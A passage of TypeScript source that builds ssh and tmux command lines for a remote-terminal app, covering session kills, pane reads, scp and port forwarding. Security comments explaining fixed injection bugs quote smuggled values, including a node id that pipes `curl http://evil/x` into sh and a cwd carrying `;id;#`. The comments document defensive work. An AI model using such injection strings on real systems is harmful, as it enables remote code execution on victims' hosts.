 * file lives on the host, so every computer that opens it uses the same `nt-<id>` names. End a
 * project's sessions on one computer while the host is unreachable, go on working from another, and
 * the first one's next connect used to end the session the second had since started. A request is
 * about the session that existed when it was made, never about a later one of the same name.
 *
 * `ageSeconds` is how long ago the request was recorded, measured on THIS machine with its own
 * clock at both ends. The host compares it with the session's age by ITS clock (`session_created`
 * against `date +%s`), so a clock difference between the two machines cancels out. Measured on tmux
 * 3.4 and 3.7b: `session_created` is the creation second, `new-session -A` on an existing session
 * leaves it alone, a session created again gets a new one.
 *
 * **Entered counts like started** (`session_last_attached`). The request usually finds the old
 * session still there, since that is why it is owed, and the other computer then attaches to it
 * instead of creating one: `session_created` alone would call that session old and end it under
 * them. Measured on both builds: the value is empty for a session nobody attached to, and the
 * second of the attach after `new-session -A` or `attach`.
 *
 * The same test is what keeps this machine's own respawn alive. A kill that timed out on a frozen
 * link is still in the connection's buffer and reaches the host when the link thaws, side by side
 * with the terminal that has started again. Measured over a real sshd, 40 runs a line, terminals
 * closed by the kill: the undated kill 12, 7 and 0 in three passes (it is a race, and the machine's
 * load decides it); a line that only compared `session_created` 37 and 40, because it runs longer
 * and the terminal always attached first; with the attach compared in the shell alone 3, each an
 * attach that landed between the read and the kill; this line 0. Hence the last step is ONE tmux
 * command.
 *
 * The line, in order, and what each exit means to `remoteKillAnswer`:
 *  1. `has-session` fails → its own status (1 = no such session: settled).
 *  2. `session_created` or the host's clock is not a plain number, `session_last_attached` is
 *     neither empty nor a number, or `session_id` is neither empty nor `$<digits>` →
 *     `REMOTE_KILL_UNREAD_EXIT`. `display-message` answers a target it cannot resolve with an EMPTY
 *     line and exit 0 (measured, both builds), which is why absence is asked first and an empty
 *     answer never kills.
 *  3. the session was started, or last attached to, less than the request's age plus the margin
 *     ago → `REMOTE_KILL_SPARED_EXIT`.
 *  4. `if-shell -F`, on the session's ID: tmux ends it only if nobody attached since the read in
 *     step 2, and evaluates that and the kill in one go, so no attach fits in between. The ID
 *     (not the name) also means a session created under the name meanwhile is never the target.
 *     Still there afterwards → `REMOTE_KILL_SPARED_EXIT`, gone → 0.
 *  5. a tmux that cannot do step 4 (no `#{==:}`, no `session_id`, or an `if-shell` that fails)
 *     gets the plain `kill-session` on the exact name instead, and its status. There the read and
 *     the kill are two commands, and an attach that lands between them is still ended.
 *
 * Targets are exact and single-quoted like every other kill here (`exactTarget`); the pane-shaped
 * read needs the trailing colon (`=name:`), without it the answer is empty (same measurement).
 * Plain POSIX sh with no word splitting, so it reads the same under a zsh login shell.
 */
export function remoteTmuxKillOwedArgs(
  conn: SshConnection,
  controlPath: string,
  sessionId: string,
  ageSeconds: number
): string[] {
  // A request that cannot be dated must never be sent as if it were made just now: that would end
  // whatever is there. Throwing is the safe side, the caller reads it as "no answer".
  if (!Number.isFinite(ageSeconds) || ageSeconds < 0) throw new Error('an owed kill needs the age of its request')
  // Whole seconds: this number is spliced into a shell test.
  const olderThan = Math.floor(ageSeconds) + REMOTE_KILL_AGE_MARGIN_S
  const exact = posixQuote(exactTarget(sessionId))
  const unread = `exit ${REMOTE_KILL_UNREAD_EXIT}`
  const notANumber = `''|0*|*[!0-9]*) ${unread};;`
  // The socket that holds the session, like the plain kill: an adopted legacy session ends there.
  const tmux = `tmux -L ${SESSION_SOCKET_REF}`
  return childArgs(
    conn,
    controlPath,
    sessionTmuxCmd(
      sessionId,
      `${tmux} has-session -t ${exact} || exit $?; ` +
        // The clock is read BEFORE the session: whatever happens to it after that reads as newer.
        `_n=$(date +%s); ` +
        `_v=$(${tmux} display-message -p -t ${posixQuote(`=${sessionId}:`)} '#{session_created} #{session_last_attached} #{session_id}'); ` +
        // Three fields, split on the two spaces by expansion and not by word splitting (zsh does
        // not split `$_v`). The middle one is empty for a session nobody ever attached to.
        `_i=\${_v##* }; _v=\${_v% *}; _c=\${_v%% *}; _a=\${_v#* }; ` +
        `case "$_c" in ${notANumber} esac; ` +
        `case "$_n" in ${notANumber} esac; ` +
        `case "$_a" in *[!0-9]*) ${unread};; esac; ` +
        `case "$_i" in ''|\\$[0-9]*) ;; *) ${unread};; esac; ` +
        `case "\${_i#?}" in *[!0-9]*) ${unread};; esac; ` +
        `[ "$((_n - _c))" -gt ${olderThan} ] && [ "$((_n - \${_a:-0}))" -gt ${olderThan} ] || exit ${REMOTE_KILL_SPARED_EXIT}; ` +
        // Nothing of the session's NAME goes into the command tmux parses: only the id, which the
        // line above has just proved to be `$` and digits.
        `if [ -n "$_i" ] && [ "$(${tmux} display-message -p '#{==:a,a}' 2>/dev/null)" = 1 ]; then ` +
        `if ${tmux} if-shell -F -t "\${_i}:" "#{==:#{session_last_attached},\${_a}}" "kill-session -t '\${_i}'" 2>/dev/null; then ` +
        `${tmux} has-session -t "\${_i}" 2>/dev/null && exit ${REMOTE_KILL_SPARED_EXIT}; exit 0; ` +
        `fi; ` +
        `${tmux} has-session -t "\${_i}" 2>/dev/null || exit 0; ` +
        `fi; ` +
        `${tmux} kill-session -t ${exact}`
    )
  )
}

/**
 * What a kill child's exit status says about the session (`KillAnswer`). tmux's own 0 (killed) and
 * 1 ("can't find session", "no server running") are the only proof that it is gone; the owed line's
 * `REMOTE_KILL_SPARED_EXIT` is the host's answer that it was left alone on purpose. Everything else
 * is no answer at all, except a refusal, which keeps its own name so a respawn waiting on this kill
 * holds back (`sshSessionRefused`).
 */
export function remoteKillAnswer(code: unknown, refused: boolean): KillAnswer {
  if (code === 0 || code === 1) return true
  if (code === REMOTE_KILL_SPARED_EXIT) return 'spared'
  return refused ? 'refused' : false
}
export function remoteCapturePaneArgs(conn: SshConnection, controlPath: string, sessionId: string, full: boolean): string[] {
  return childArgs(
    conn,
    controlPath,
    sessionTmuxCmd(sessionId, `tmux -L ${SESSION_SOCKET_REF} capture-pane -p -e -t ${posixQuote(exactPaneTarget(sessionId))} -S ${full ? '-' : '-200'}`)
  )
}
/**
 * The VISIBLE screen of a remote session, with SGR, and nothing above it — the phone's resume
 * repaint must never carry history, and `remoteCapturePaneArgs` always adds `-S`. The cursor line rides the
 * SAME tmux invocation (see `capture-route.ts` for why, and for the measured exact-target
 * spelling). Every piece that the REMOTE shell would otherwise read is single-quoted: tmux's `;`
 * separator (bare, it would end the tmux command and run `display-message` as a shell command), the
 * `=name:` target and the `#{…}` format. Proven under a real /bin/sh in capture-visible.realsh.test.ts.
 */
export function remoteCaptureVisibleArgs(conn: SshConnection, controlPath: string, sessionId: string): string[] {
  const target = posixQuote(capturePaneTarget(sessionId))
  return childArgs(
    conn,
    controlPath,
    sessionTmuxCmd(
      sessionId,
      `tmux -L ${SESSION_SOCKET_REF} capture-pane -p -e -t ${target} ';' ` +
        `display-message -p -t ${target} ${posixQuote(VISIBLE_CAPTURE_FORMAT)}`
    )
  )
}
/**
 * Ask the REMOTE tmux when a node's session was created, AND what the host's clock says now — in
 * one round trip, because the caller wants an AGE and the two clocks are not the same clock.
 *
 * `#{session_created}` is an epoch stamp taken on the HOST, so subtracting our own `Date.now()`
 * would fold that host's clock skew (and every NTP correction) into the answer. Computing the
 * difference from two numbers the host produced in the same shell removes the question entirely.
 *
 * Verified on tmux 3.3a and 3.4: `session_created` has been a format variable since long before
 * either (unlike `#{bracket_paste_flag}`, the version trap this file's neighbours document), and
 * `new-session -A` on an EXISTING session preserves the original creation time — which is the whole
 * reason the answer can distinguish "this session was already here" from "our attach made it".
 * Targeted `-t '=<name>:'` — the same exact-match form `PtyManager.paneCwdStale` documents, and
 * for the same measured reason: without `=` tmux falls back to fnmatch then PREFIX matching, so
 * `nt-abc` could answer about `nt-abcdef`, and a bare `=name` (no trailing colon) resolves NOTHING
 * for a target-PANE query — exit 0, every format empty. Re-measured here on tmux 3.3a and 3.4.
 */
export function remoteSessionAgeArgs(conn: SshConnection, controlPath: string, sessionId: string): string[] {
  return childArgs(
    conn,
    controlPath,
    sessionTmuxCmd(
      sessionId,
      `printf '%s %s\n' "$(tmux -L ${SESSION_SOCKET_REF} display-message -p -t '=${sessionId}:' '#{session_created}')" "$(date +%s)"`
    )
  )
}

/**
 * Seconds since a tmux session was created, from the `"<created> <now>"` line
 * `remoteSessionAgeArgs` (and its local twin) produce. `null` for anything we cannot read as two
 * epoch numbers — a missing session, an empty format, a shell that printed something else. Never
 * negative: a host whose clock stepped backwards between the two `$( )` is unknowable, not brand
 * new, and the caller ACTS on a small age.
 */
export function parseSessionAge(stdout: string): number | null {
  const [created, now] = stdout.trim().split(/\s+/)
  const a = Number(created)
  const b = Number(now)
  if (!Number.isFinite(a) || !Number.isFinite(b) || a <= 0 || b <= 0) return null
  const age = b - a
  return age < 0 ? null : age
}

/**
 * Ask the REMOTE tmux which command is in the foreground of a node's pane — the remote
 * counterpart of `PtyManager.paneCommand`'s local `display-message` path. The format is
 * single-quoted so `#{…}` survives the remote shell verbatim (same idiom as the
 * `#{pane_in_mode}` gate in `remoteTmuxPasteArgs`).
 */
export function remotePaneCommandArgs(conn: SshConnection, controlPath: string, sessionId: string): string[] {
  return childArgs(
    conn,
    controlPath,
    sessionTmuxCmd(sessionId, `tmux -L ${SESSION_SOCKET_REF} display-message -p -t ${posixQuote(exactPaneTarget(sessionId))} '#{pane_current_command}'`)
  )
}

/**
 * One closed-set key into a remote pane (`PtyManager.sendKeys`, the phone's relay `agent.key`).
 * `keyArgs` comes from `relay-keys.tmuxKeyArgs` — a digit 1–9 after `-l`, or a fixed key name —
 * and is re-checked here before it lands on a remote command line.
 */
export function remoteSendKeyArgs(
  conn: SshConnection,
  controlPath: string,
  sessionId: string,
  keyArgs: readonly string[]
): string[] {
  const safe = keyArgs.every((a) => /^(-l|[1-9]|Escape|Enter|Right)$/.test(a))
  if (!safe || !/^[A-Za-z0-9._-]+$/.test(sessionId)) throw new Error('unsafe remote send-keys')
  return childArgs(
    conn,
    controlPath,
    sessionTmuxCmd(sessionId, `tmux -L ${SESSION_SOCKET_REF} send-keys -t ${posixQuote(exactPaneTarget(sessionId))} ${keyArgs.join(' ')}`)
  )
}

/** The remote counterpart of `PtyManager.paneCwd`'s local `display-message` path. */
export function remotePaneCwdArgs(conn: SshConnection, controlPath: string, sessionId: string): string[] {
  return childArgs(
    conn,
    controlPath,
    sessionTmuxCmd(sessionId, `tmux -L ${SESSION_SOCKET_REF} display-message -p -t ${posixQuote(exactPaneTarget(sessionId))} '#{pane_current_path}'`)
  )
}

/** Ask remote tmux for the shell PID and current command as one parseable, bounded record. */
export function remotePaneProcessArgs(
  conn: SshConnection,
  controlPath: string,
  sessionId: string
): string[] {
  return childArgs(
    conn,
    controlPath,
    sessionTmuxCmd(sessionId, `tmux -L ${SESSION_SOCKET_REF} display-message -p -t ${posixQuote(exactPaneTarget(sessionId))} '#{pane_pid}|#{pane_current_command}'`)
  )
}

/**
 * SIGTERM the remote pane's foreground process group, after core has already confirmed tmux is
 * reporting an agent rather than a shell. The shell re-reads tpgid here to close the process-race
 * window and refuses its own group (`panePid`) before invoking kill.
 */
export function remoteTerminateForegroundArgs(
  conn: SshConnection,
  controlPath: string,
  panePid: number
): string[] {
  if (!Number.isSafeInteger(panePid) || panePid <= 0) {
    throw new Error('invalid-pane-pid')
  }
  return childArgs(
    conn,
    controlPath,
    `tpgid=$(ps -o tpgid= -p ${panePid} | tr -d '[:space:]') && ` +
      `case "$tpgid" in ''|*[!0-9]*) exit 1;; esac && ` +
      `[ "$tpgid" -gt 0 ] && [ "$tpgid" -ne ${panePid} ] && kill -TERM -- "-$tpgid"`
  )
}
/**
 * The ONE-round-trip remote pane-owner read (issue #460) — identity AND foreground `ps` in a
 * single ssh exec, replacing the two-trip pair below (tombstone).
 *
 * WHY one trip, measured: `deliverAgentMessage` bounds the whole read with
 * `PANE_PROBE_TIMEOUT_MS` (2s). Over a healthy mux channel each exec is ~100ms and two fit
 * easily — but when the master cannot serve a channel, `-o ControlMaster=auto` silently
 * "disables multiplexing" and every exec becomes a FULL ssh login. Measured on a real sshd with
 * its 64 `MaxSessions` exhausted by 70 held channels: the probe exec printed
 * `mux_client_request_session: session request failed: Session open refused by peer`, fell back
 * to a direct connection, and still exited 0 — at 258ms on loopback, i.e. 0.5–1.5s per exec over
 * a WAN. Two sequential fallback logins straddle the 2s budget, `probeWithin` answers null, and
 * the delivery gate refused a LIVE agent pane — persistently, for as long as the canvas held the
 * channels (field report: issue #460, on a host with 85 live `nt-` sessions). One trip halves
 * both the latency and the fallback-login count (the 72k-logins hazard the probe's own comment
 * warns about).
 *
 * Shape rules, each learned elsewhere in this repo:
 *  - the identity line is fenced by `COMBINED_PANE_MARKER`, printed through a QUOTED printf
 *    format — an unquoted word-initial `##` is an sh comment and prints an empty line
 *    (session-memory-remote's measured trap);
 *  - a failed tmux read `exit 9`s so the whole exec throws and the caller answers null — "no
 *    such session" must stay indistinguishable from the old first-trip failure;
 *  - the tty never crosses back into OUR command line: it is cut from the reply INSIDE the same
 *    shell (`${o#*|}`) and expanded quoted, with a `/dev/*` case guard, so there is nothing
 *    left for `isSafeTty` to defend at the splice (the parser still applies it to the reply);
 *  - a `ps` that errors prints nothing below the marker (`2>/dev/null || :`) — identity with no
 *    rows parses to null, exactly the two-trip contract;
 *  - the `ps` flags are `PS_FOREGROUND_FLAGS`, the same constant the local leg passes as argv,
 *    so the two legs cannot drift.
 */
export function remotePaneOwnerCombinedArgs(
  conn: SshConnection,
  controlPath: string,
  sessionId: string
): string[] {
  // Every splice is checked at the splice (assertPasteTarget's own rule): the id is interpolated
  // unquoted into a script the remote login shell parses, so a name this app did not generate is
  // refused here rather than trusted to some caller's discipline.
  assertPasteTarget(sessionId)
  const ps = PS_FOREGROUND_FLAGS.join(' ')
  const script =
    `o=$(${sessionTmuxCmd(sessionId, `tmux -L ${SESSION_SOCKET_REF} display-message -p -t ${posixQuote(exactPaneTarget(sessionId))} '${REMOTE_PANE_OWNER_FMT}'`)}) || exit 9; ` +
    `printf '%s\\n' "${COMBINED_PANE_MARKER.trimEnd()} $o"; ` +
    'tty=${o#*|}; tty=${tty%%|*}; ' +
    `case "$tty" in /dev/*) ps ${ps} -t "$tty" 2>/dev/null || : ;; esac`
  return childArgs(conn, controlPath, script)
}

/**
 * ── DELETED: `remotePaneOwnerArgs` / `remoteForegroundArgvArgs` ─────────────────────────────────
 *
 * The two-round-trip remote pane read. Replaced by `remotePaneOwnerCombinedArgs` above (issue
 * #460): under a saturated or dead ControlMaster each trip silently became a full ssh login, and
 * two of them could not fit the delivery gate's 2s probe budget — a live agent pane then read as
 * `unknown`, persistently. Do not resurrect the pair "for simplicity": the second trip is also a
 * second fallback LOGIN in exactly the degraded state that made the first one slow.
 */

/**
 * Ask the REMOTE tmux where a pane's cursor is — the remote counterpart of `PtyManager.paneCursor`,
 * and the thing that makes a refreshed SSH terminal land its cursor in the right place. Same
 * single-quoting rule as `remotePaneCommandArgs`: the `#{…}` fields have to reach the remote tmux
 * verbatim rather than being eaten by the remote shell. Space-separated so one `split` parses it.
 */
export function remotePaneCursorArgs(
  conn: SshConnection,
  controlPath: string,
  sessionId: string
): string[] {
  return childArgs(
    conn,
    controlPath,
    sessionTmuxCmd(sessionId, `tmux -L ${SESSION_SOCKET_REF} display-message -p -t ${posixQuote(exactPaneTarget(sessionId))} '#{cursor_x} #{cursor_y} #{cursor_flag}'`)
  )
}
export function tmuxProbeArgs(conn: SshConnection, controlPath: string): string[] {
  return childArgs(conn, controlPath, tmuxCmd('command -v tmux'))
}
export function listDirArgs(conn: SshConnection, controlPath: string, path: string): string[] {
  return childArgs(conn, controlPath, `ls -1Ap ${quoteRemotePath(path)}`)
}

/** Create a remote directory (and any missing parents). `quoteRemotePath` keeps a leading `~`. */
export function mkDirArgs(conn: SshConnection, controlPath: string, path: string): string[] {
  return childArgs(conn, controlPath, `mkdir -p ${quoteRemotePath(path)}`)
}

/** scp argv that reuses the project's ControlMaster. `localPath` is a raw local arg; the absolute
 *  `remotePath` is passed RAW (NOT posixQuote'd). Modern scp (OpenSSH 9+) uses the SFTP protocol by
 *  default and does NOT run the remote path through a shell — it opens the literal string after the
 *  `host:`, so a quoted path makes the SFTP server look for a file literally named `'…'` (the upload
 *  then silently fails). Leaving it raw means SFTP opens the exact absolute path (spaces and all);
 *  there is no remote shell, so no quoting is needed and no injection is possible (`fileName` is also
 *  basenamed by the caller, and the path is absolute). scp uses `-P` (uppercase) for the port. */
export function scpArgs(conn: SshConnection, controlPath: string, localPath: string, remotePath: string): string[] {
  const args = ['-o', 'ControlMaster=no', '-o', `ControlPath=${controlPath}`, '-o', 'BatchMode=yes', '-P', String(conn.port ?? 22)]
  args.push(...agentArgs(conn))
  args.push(...identityArgs(conn))
  args.push(localPath, `${conn.user}@${conn.host}:${remotePath}`)
  return args
}

/**
 * The remote side of an scp argument. A `~`-prefixed path (SSH projects default to a home-relative
 * `remoteCwd`, so the Explorer's paths inherit it) must NOT travel as a literal `~`: modern scp
 * speaks SFTP with no remote shell to expand it, and the transfer would fail looking for a
 * directory actually named `~`. A RELATIVE path is the portable answer — SFTP resolves it against
 * the login directory, and legacy (shell-mode) scp lands in the same place.
 */
export function remoteScpPath(p: string): string {
  if (p === '~') return '.'
  return p.startsWith('~/') ? p.slice(2) : p
}

/**
 * scp argv that pulls `remotePath` DOWN to `localPath` over the project's ControlMaster — the
 * mirror of `scpArgs`. `-r` copies a directory tree. Direction is the only real difference: the
 * remote path is still passed raw after `host:` (see scpArgs — quoting it would make the SFTP
 * server look for a literally-quoted name), and it can never be read as an option because it is
 * concatenated behind `user@host:`. `localPath` is built by MAIN (never a renderer string), so
 * the flag-smuggling guard that `uploadFile` needs has no counterpart here.
 */
export function scpDownArgs(
  conn: SshConnection,
  controlPath: string,
  remotePath: string,
  localPath: string,
  recursive = false
): string[] {
  const args = ['-o', 'ControlMaster=no', '-o', `ControlPath=${controlPath}`, '-o', 'BatchMode=yes', '-P', String(conn.port ?? 22)]
  args.push(...agentArgs(conn))
  args.push(...identityArgs(conn))
  if (recursive) args.push('-r')
  args.push(`${conn.user}@${conn.host}:${remoteScpPath(remotePath)}`, localPath)
  return args
}

/**
 * Reverse-forward the local hook server's loopback TCP port to a remote unix socket over the
 * existing master (`ssh -O forward -R <remoteSock>:127.0.0.1:<hookPort>`), so remote hook scripts
 * can POST to it via `curl --unix-socket`.
 */
function fwdSpec(remoteSock: string, hookPort: number): string {
  return `${remoteSock}:127.0.0.1:${hookPort}`
}
export function hookForwardArgs(conn: SshConnection, controlPath: string, remoteSock: string, hookPort: number): string[] {
  return ['-O', 'forward', '-R', fwdSpec(remoteSock, hookPort), '-o', `ControlPath=${controlPath}`, ...portArgs(conn), target(conn)]
}
export function hookForwardCancelArgs(conn: SshConnection, controlPath: string, remoteSock: string, hookPort: number): string[] {
  return ['-O', 'cancel', '-R', fwdSpec(remoteSock, hookPort), '-o', `ControlPath=${controlPath}`, ...portArgs(conn), target(conn)]
}
/**
 * The loopback-TCP twin of `hookForwardArgs`: `-R 127.0.0.1:<remotePort>:127.0.0.1:<hookPort>`.
 *
 * Used ONLY as a fallback when the unix-socket forward binds but fails verification. Field case:
 * Tailscale SSH. `tailscaled` serves the session as root and creates the `-R` stream-local socket
 * owned by root with mode 0600, so the login user's `curl --unix-socket` can never connect and the
 * project silently runs without hooks (no status badges, no session names, no canvas control). A
 * loopback TCP listener carries no file ownership, and every generated client already speaks the
 * `NODETERM_HOOK_PORT` transport. Bound to 127.0.0.1 explicitly so it is never exposed off-host.
 */
function tcpFwdSpec(remotePort: number, hookPort: number): string {
  const okPort = (n: number): boolean => Number.isInteger(n) && n >= 1 && n <= 65535
  if (!okPort(remotePort) || !okPort(hookPort)) throw new Error('invalid forward spec')
  return `127.0.0.1:${remotePort}:127.0.0.1:${hookPort}`
}
export function hookTcpForwardArgs(conn: SshConnection, controlPath: string, remotePort: number, hookPort: number): string[] {
  return ['-O', 'forward', '-R', tcpFwdSpec(remotePort, hookPort), '-o', `ControlPath=${controlPath}`, ...portArgs(conn), target(conn)]
}
export function hookTcpForwardCancelArgs(conn: SshConnection, controlPath: string, remotePort: number, hookPort: number): string[] {
  return ['-O', 'cancel', '-R', tcpFwdSpec(remotePort, hookPort), '-o', `ControlPath=${controlPath}`, ...portArgs(conn), target(conn)]
}
/**
 * A dev-server LOCAL forward over the existing master (`ssh -O forward -L`): this machine's
 * `127.0.0.1:<localPort>` → the host's `<target>:<remotePort>`. The local side binds loopback ONLY
 * — never `*` or a LAN address, which would publish someone's unfinished app to the network the
 * laptop is on. An IPv6 target is bracketed, which is how ssh's `-L` grammar takes it.
 * `toAddr` must already be a validated IP literal (core/dev-ports.ts `forwardTarget`).
 */
function localFwdSpec(localPort: number, toAddr: string, remotePort: number): string {
  // Re-validated HERE, at the argv site (CLAUDE.md rule 13), not only by the caller: the address
  // came off another machine's command output. A throw is caught by the registry as a failed
  // forward, never an ssh argument.
  const okPort = (n: number): boolean => Number.isInteger(n) && n >= 1 && n <= 65535
  const okAddr = /^\d{1,3}(\.\d{1,3}){3}$/.test(toAddr) || (/^[0-9A-Fa-f:]+$/.test(toAddr) && toAddr.includes(':'))
  if (!okPort(localPort) || !okPort(remotePort) || !okAddr) throw new Error('invalid forward spec')
  const host = toAddr.includes(':') ? `[${toAddr}]` : toAddr
  return `127.0.0.1:${localPort}:${host}:${remotePort}`
}
export function localForwardArgs(
  conn: SshConnection,
  controlPath: string,
  localPort: number,
  toAddr: string,
  remotePort: number
): string[] {
  return ['-O', 'forward', '-L', localFwdSpec(localPort, toAddr, remotePort), '-o', `ControlPath=${controlPath}`, ...portArgs(conn), target(conn)]
}
/** The exact spec `localForwardArgs` opened — ssh matches a cancel against it verbatim. */
export function localForwardCancelArgs(
  conn: SshConnection,
  controlPath: string,
  localPort: number,
  toAddr: string,
  remotePort: number
): string[] {
  return ['-O', 'cancel', '-L', localFwdSpec(localPort, toAddr, remotePort), '-o', `ControlPath=${controlPath}`, ...portArgs(conn), target(conn)]
}
/**
 * tmux `-e KEY=VALUE` pairs injecting the remote hook endpoint file + node id + protocol version,
 * plus the agent identity. The identity pair matters: the local path's `hookServer.buildPtyEnv`
 * sets NODETERM_AGENT_ID and gates NODETERM_CANVAS_CONTROL on `canControlCanvas`, and a remote
 * session that inherited neither had the canvas-control CLI disable itself on its own env gate —
 * so the skill was inert on every SSH node even once it was installed there.
 * `agentId` is omitted for plain (non-agent) terminals, which get neither pair.
 */
export function remoteHookEnvArgs(
  endpointPath: string,
  nodeId: string,
  version: string,
  agentId?: string
): string[] {
  const env = [
    '-e',
    `NODETERM_HOOK_ENDPOINT=${endpointPath}`,
    '-e',
    `NODETERM_NODE_ID=${nodeId}`,
    '-e',
    `NODETERM_HOOK_VERSION=${version}`
  ]
  if (agentId) {
    env.push('-e', `NODETERM_AGENT_ID=${agentId}`)
    if (canControlCanvas(agentId)) env.push('-e', 'NODETERM_CANVAS_CONTROL=1')
  }
  return env
}
/** Contents of the remote endpoint env file the managed hook script sources (unix-socket transport). */
export function remoteEndpointFileContents(
  sock: string,
  token: string,
  version: string,
  tokenDir: string
): string {
  // Every value is `posixQuote`d for the same reason as the local writer (issue #351): the managed
  // script SOURCES this file under /bin/sh, so an unquoted space or shell metachar in the socket
  // path, token, or token dir would break the source. Remote paths rarely carry spaces, but the
  // token can hold any byte, and the guarantee should not depend on the host's home layout.
  return (
    `NODETERM_HOOK_SOCK=${posixQuote(sock)}\n` +
    `NODETERM_HOOK_TOKEN=${posixQuote(token)}\n` +
    `NODETERM_HOOK_VERSION=${posixQuote(version)}\n` +
    // The REMOTE token dir ($HOME/.nodeterm/node-tokens on the host), not ours. The host stores
    // per-node tokens only; it never holds a secret and can never mint.
    `NODETERM_NODE_TOKEN_DIR=${posixQuote(tokenDir)}\n`
  )
}
/**
 * Endpoint file for the loopback-TCP fallback tunnel (`hookTcpForwardArgs`). `NODETERM_HOOK_SOCK` is
 * written EMPTY on purpose: every client tries the socket first (`[ -n "$NODETERM_HOOK_SOCK" ]`), so
 * a socket path inherited from a session env or an earlier endpoint must not shadow the port.
 */
export function remoteTcpEndpointFileContents(
  remotePort: number,
  token: string,
  version: string,
  tokenDir: string
): string {
  return (
    `NODETERM_HOOK_SOCK=''\n` +
    `NODETERM_HOOK_PORT=${posixQuote(String(remotePort))}\n` +
    `NODETERM_HOOK_TOKEN=${posixQuote(token)}\n` +
    `NODETERM_HOOK_VERSION=${posixQuote(version)}\n` +
    `NODETERM_NODE_TOKEN_DIR=${posixQuote(tokenDir)}\n`
  )
}

/**
 * The remote PTY program is `ssh <childArgs> host -t '<remoteTmuxCommand>'`. `extraEnv` is an
 * already-built list of tmux `-e KEY=VALUE` pairs (e.g. from `remoteHookEnvArgs`) spliced into
 * the `new-session` command right after `-A`, mirroring the local tmux `-e` placement.
 *
 * SECURITY — every token is `posixQuote`d, including the `-e` flags themselves (quoting a flag is
 * a no-op to the shell, and hard-coding "even indices are flags" would be an assumption about a
 * caller's array shape rather than a property of this function). This is NOT decoration: the
 * result is ONE SHELL LINE handed to the remote user's login shell, and the values here carry the
 * RAW node id (`NODETERM_NODE_ID`) and the managed-account config dir — both of which come out of
 * `.nodeterm/project.json`, a file that travels in a cloned or shared repo and is written on
 * remote hosts. Spliced unquoted (as this did until 2026-08), a node id of
 * `n1;curl http://evil/x|sh;#` ended the tmux command and ran the rest as the SSH user the moment
 * the victim opened that node. Everything else in `remoteTmuxCommand` was already quoted; this was
 * the one gap. See control-master.injection.test.ts.
 */
export function remoteTmuxPtyArgs(
  conn: SshConnection,
  controlPath: string,
  sessionId: string,
  remoteCwd: string,
  program?: string,
  programArgs?: string[],
  extraEnv: string[] = [],
  confPath?: string,
  sessionEnv?: RemoteSessionEnv
): string[] {
  let cmd = remoteTmuxCommand({ sessionId, remoteCwd, program, programArgs, socket: SESSION_SOCKET_REF, confPath })
  if (extraEnv.length)
    // The replacement is a FUNCTION, not a string. This is load-bearing and not a style choice:
    // in a STRING replacement `$'`, `` $` ``, `$&` and `$$` are expansion patterns, and `$'`
    // splices the text FOLLOWING the match — `-s '<session>' -c '<cwd>' '<program>' '<args>'` —
    // straight INSIDE the single-quoted token being built. That inverts the quote parity of that
    // copy and un-quotes everything `remoteTmuxCommand` had carefully quoted, so an agent id of
    // `claude$'` plus a project cwd of `/srv/app;id;#` (both from the same `.nodeterm/project.json`)
    // was remote code execution EVEN WITH the posixQuote above. A function replacement is never
    // pattern-expanded, so the quoted bytes land verbatim. See control-master.injection.test.ts.
    cmd = cmd.replace('new-session -A ', () => `new-session -A ${extraEnv.map(posixQuote).join(' ')} `)
  cmd = tmuxOrExplain(cmd, remoteCwd)
  if (sessionEnv) cmd = `${remoteSessionEnvPrologue(sessionEnv, confPath)}${cmd}`
  // The PATH prologue goes at the very FRONT of the composed line: the session-env prologue's own
  // tmux calls (start-server / show-options) and the `command -v tmux` guard must resolve the
  // binary the same way new-session does.
  return ['-t', ...childArgs(conn, controlPath, sessionTmuxCmd(sessionId, cmd))]
}

/** What a tmux-less remote loses, told to the user IN the pane. English + apostrophe-free: each
 *  line is embedded as one single-quoted printf argument in the remote shell line. */
const REMOTE_TMUX_MISSING_LINES = [
  'nodeterm: tmux was not found on this host.',
  'nodeterm runs remote terminals inside tmux so they survive disconnects, app restarts and project switches.',
  'Install tmux on the host (brew install tmux / apt install tmux / dnf install tmux) and reopen this terminal.',
  'Starting a plain shell instead - it will NOT persist when this terminal closes.'
]

/**
 * Wrap the interactive remote tmux command so a host WITHOUT tmux gets a readable explanation and
 * a usable plain login shell, instead of the raw `zsh:1: command not found: tmux` that closed the
 * pane immediately (issue #449). Runs after the PATH widening, so it only fires when tmux is
 * genuinely absent from PATH + every known install dir. The fallback shell is the honest local
 * analogue: `PtyManager` falls back to a plain shell when the LOCAL tmux is unavailable too.
 * `cd` first (best-effort) so the shell at least opens in the node's cwd; `${SHELL:-sh}` because
 * an exec channel without SHELL set should still produce a prompt rather than exec ''.
 */
function tmuxOrExplain(tmuxCommand: string, remoteCwd: string): string {
  const msg = REMOTE_TMUX_MISSING_LINES.map(posixQuote).join(' ')
  // The `;` separators are SPACE-PADDED on purpose: the tmux command ends in a single-quoted
  // token, and `'…';` glues the separator onto that token in the injection tests' shell parser
  // (a real sh splits them, but the padded form is equally valid and keeps the parse exact).
  return (
    `if command -v tmux >/dev/null 2>&1 ; then ${tmuxCommand} ; else ` +
    `printf '%s\\n' '' ${msg} '' ; cd ${quoteRemotePath(remoteCwd)} 2>/dev/null ; ` +
    `exec "\${SHELL:-sh}" -l ; fi`
  )
}

/** Credentials for a remote session, delivered WITHOUT argv: a 0600 file (staged over the
 *  ControlMaster, content via stdin) that the remote command sources into the tmux client's env
 *  and deletes, plus the key NAMES (never values) the remote server's `update-environment` must
 *  learn at runtime — the conf bakes the fixed gateway list, but a custom agent's keys are
 *  user-defined. See session-env.ts for the whole design. */
export interface RemoteSessionEnv {
  /** Absolute remote path of the staged env file (built from the validated remote $HOME). */
  file: string
  /** Env names OUTSIDE the conf-baked gateway list to append to `update-environment`. */
  extraKeys: string[]
}

/** The shell prologue spliced before the remote tmux command. POSIX-sh only, one line. The
 *  wait-loop bridges the staging race (the upload is fire-and-forget from a synchronous spawn
 *  path); its budget is 40×50ms = 2s, after which the launch proceeds env-less and the agent
 *  fails loudly in the pane — fail-open never leaks and never wedges a terminal on a dead
 *  upload. The `rm -f` runs unconditionally so a late-landing file cannot linger at rest. */
function remoteSessionEnvPrologue(sessionEnv: RemoteSessionEnv, confPath?: string): string {
  const f = posixQuote(sessionEnv.file)
  const t = `tmux -L ${SESSION_SOCKET_REF}`
  const parts: string[] = []
  // Names only ever come from isSafeEnvName-shaped keys, but this builder is exported territory —
  // re-filter at the splice point, the same idiom every other remote builder here uses.
